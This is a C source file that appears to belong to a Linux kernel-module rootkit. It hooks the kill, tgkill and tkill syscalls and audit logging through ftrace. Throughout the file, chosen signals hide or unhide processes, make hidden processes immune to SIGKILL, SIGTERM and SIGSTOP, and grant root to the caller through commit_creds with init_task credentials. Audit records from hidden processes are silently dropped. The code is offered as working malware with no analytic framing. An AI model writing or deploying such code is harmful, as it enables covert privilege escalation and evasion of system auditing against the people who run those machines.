#include <linux/module.h>
#include <linux/signal.h>
#include <linux/sched.h>
#include <linux/audit.h>

#include "sys_hooks.h"
#include "ftrace_helper.h"

asmlinkage long (*orig_kill)(const struct pt_regs *regs);
asmlinkage long (*orig_tgkill)(const struct pt_regs *regs);
asmlinkage long (*orig_tkill)(const struct pt_regs *regs);

struct audit_buffer *(*orig_audit_log_start)(struct audit_context *ctx,
	gfp_t gfp_mask, int type);

static int (*k_commit_creds)(struct cred *new);
static struct cred *(*k_prepare_kernel_cred)(struct task_struct *daemon);
static void *k_init_task;

static void escalate_caller(void)
{
	if (!k_commit_creds) {
		k_commit_creds = (void *)resolve_sym("commit_creds");
		k_prepare_kernel_cred = (void *)resolve_sym("prepare_kernel_cred");
		k_init_task = (void *)resolve_sym("init_task");
	}
	if (!k_commit_creds || !k_prepare_kernel_cred || !k_init_task)
		return;
	k_commit_creds(k_prepare_kernel_cred(k_init_task));
}

static long handle_sig(pid_t pid, int sig,
	asmlinkage long (*orig)(const struct pt_regs *),
	const struct pt_regs *regs)
{
	if (sig == SIGPWR) {
		if (pid > 0)
			filters_add_pid(pid);
		return 0;
	}
	if (!pid_is_hidden(pid))
		return orig(regs);
	switch (sig) {
	case SIGKILL:
	case SIGTERM:
	case SIGSTOP:
		return 0;
	case SIGURG:
		filters_remove_pid(pid);
		return 0;
	case SIGWINCH:
		escalate_caller();
		return 0;
	default:
		return orig(regs);
	}
}

asmlinkage long hooked_kill(const struct pt_regs *regs)
{
	return handle_sig((pid_t)regs->di, (int)regs->si, orig_kill, regs);
}

asmlinkage long hooked_tgkill(const struct pt_regs *regs)
{
	return handle_sig((pid_t)regs->di, (int)regs->dx, orig_tgkill, regs);
}

asmlinkage long hooked_tkill(const struct pt_regs *regs)
{
	return handle_sig((pid_t)regs->di, (int)regs->si, orig_tkill, regs);
}

struct audit_buffer *hooked_audit_log_start(struct audit_context *ctx,
	gfp_t gfp_mask, int type)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return NULL;
	return orig_audit_log_start(ctx, gfp_mask, type);
}
